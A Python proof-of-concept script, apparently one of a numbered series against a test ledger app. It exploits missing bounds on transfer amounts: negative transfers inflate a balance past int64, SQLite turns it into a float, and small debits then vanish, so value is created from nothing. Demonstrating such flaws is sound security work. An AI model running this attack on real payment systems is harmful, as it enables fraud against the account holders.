#!/usr/bin/env python3
"""FLAW: amount has no upper bound, so a balance can be pushed past 2**63 where SQLite
silently switches the column to REAL - after which debits smaller than the float's ULP
round away to nothing and the source account can be spent from forever."""
from _common import banner, register, balance, transfer, verdict

banner("04 - Unbounded amount overflows int64 into REAL, destroying ledger precision",
       "no cap on amount; SQLite coerces integer overflow to float, so small debits vanish")

attacker, atk_h = register("attacker")
sink, sink_h = register("sink")
victim, vic_h = register("mule")

# Step 1: three negative-amount credits (see exploit 02) push the balance over 2**63.
print("\n  step 1: inflate the attacker balance past int64 using negative amounts")
for i in range(3):
    transfer(attacker, sink, -(2 ** 62), atk_h)
    print(f"    mint {i + 1}: balance = {balance(attacker, atk_h)!r}")

inflated = balance(attacker, atk_h)
is_float = isinstance(inflated, float)
print(f"\n  balance is now a {type(inflated).__name__}: {inflated!r}")
print("  the float's ULP at this magnitude is 4096 - any debit under 2048 rounds to zero")

# Step 2: spend repeatedly with amount < ULP/2. The source is never actually debited.
ROUNDS, AMOUNT = 25, 1000
a0, v0 = balance(attacker, atk_h), balance(victim, vic_h)
print(f"\n  step 2: {ROUNDS} transfers of {AMOUNT} from account {attacker} -> {victim}")
for _ in range(ROUNDS):
    transfer(attacker, victim, AMOUNT, atk_h)
a1, v1 = balance(attacker, atk_h), balance(victim, vic_h)

print(f"\n  attacker account {attacker}: {a0!r} -> {a1!r}   debited: {a1 != a0}")
print(f"  mule     account {victim}: {v0} -> {v1}   gained {v1 - v0}")

verdict(is_float and a1 == a0 and v1 - v0 == ROUNDS * AMOUNT,
        f"{ROUNDS * AMOUNT} units created from nothing - the source balance never moved; "
        f"the ledger no longer conserves value")
